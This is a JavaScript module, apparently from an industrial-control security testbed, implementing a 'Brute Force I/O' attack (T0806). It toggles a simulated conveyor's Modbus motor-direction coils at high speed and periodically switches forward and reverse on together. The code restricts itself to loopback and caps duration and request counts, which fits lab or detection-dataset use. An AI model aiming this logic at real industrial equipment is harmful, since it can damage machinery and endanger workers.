// a3.js - A3: Brute Force I/O (T0806). The attacker hammers the motor-direction
// coils on the I/O station: it rapidly toggles MC_FWD (coil 0) and MC_REV
// (coil 1), and periodically drives BOTH on at once - the dangerous
// forward-and-reverse condition. The belt judders; sustained, it is a clear
// abuse of the output points.
//
//   - step(): one toggle action, for the deterministic test mode.
//   - runLive(): a paced loop (setImmediate, not setTimeout) for `npm run ot`.
import { createMaster } from '../server/modbus-client.js';
import { assertLoopback, clampDuration, CAPS } from './guard.js';

export const META = Object.freeze({
  id: 'A3',
  technique: 'T0806',
  name: 'Brute Force I/O',
  target: 'io-station',
  impact: 'rapid MC_FWD/MC_REV toggling; belt judder, forward+reverse at once',
});

const COIL_MC_FWD = 0;
const COIL_MC_REV = 1;

/** Open a brute-force client against the I/O station. */
export async function connectA3({ port, host = '127.0.0.1' } = {}) {
  assertLoopback(host);
  const master = createMaster({ unitId: 1 });
  await master.connect(port, host);
  let n = 0;
  let writes = 0;

  // Cycle of direction states, including the illegal both-on every 4th step.
  async function apply(fwd, rev) {
    await master.writeSingleCoil(COIL_MC_FWD, fwd);
    await master.writeSingleCoil(COIL_MC_REV, rev);
    writes += 2;
  }

  return {
    meta: META,
    get localPort() {
      return master.localPort;
    },
    get writes() {
      return writes;
    },
    /** One toggle action in the cycle: FWD, REV, BOTH-ON, OFF, ... */
    async step() {
      const phase = n++ % 4;
      if (phase === 0) await apply(true, false);
      else if (phase === 1) await apply(false, true);
      else if (phase === 2) await apply(true, true); // forward + reverse together
      else await apply(false, false);
    },
    async close() {
      await master.close();
    },
  };
}

/** Live (paced) A3 run. Default ~400 toggle actions/s so it clearly out-paces
 * the PLC's output refresh; still bounded by the caps. */
export function runLive({ port, host = '127.0.0.1', durationMs = 8_000, rateHz = 400, labels = null, onWrite = null } = {}) {
  const dur = clampDuration(durationMs);
  const stepMs = 1000 / Math.max(1, Math.min(2000, Number(rateHz) || 400));
  let stopped = false;
  let client = null;
  let labelRow = null;

  const done = (async () => {
    client = await connectA3({ port, host });
    labelRow = labels?.start(META.id, META.technique, META.target, META.name) ?? null;
    const deadline = Date.now() + dur;
    let next = Date.now();
    try {
      while (!stopped && Date.now() < deadline && client.writes < CAPS.maxRequests) {
        await client.step();
        onWrite?.(client.writes);
        next += stepMs;
        while (!stopped && Date.now() < next && Date.now() < deadline) await new Promise((r) => setImmediate(r));
      }
    } finally {
      labels?.end(labelRow, `${client.writes} writes`);
      await client.close();
    }
    return { writes: client.writes };
  })();

  return {
    done,
    stop() {
      stopped = true;
    },
  };
}
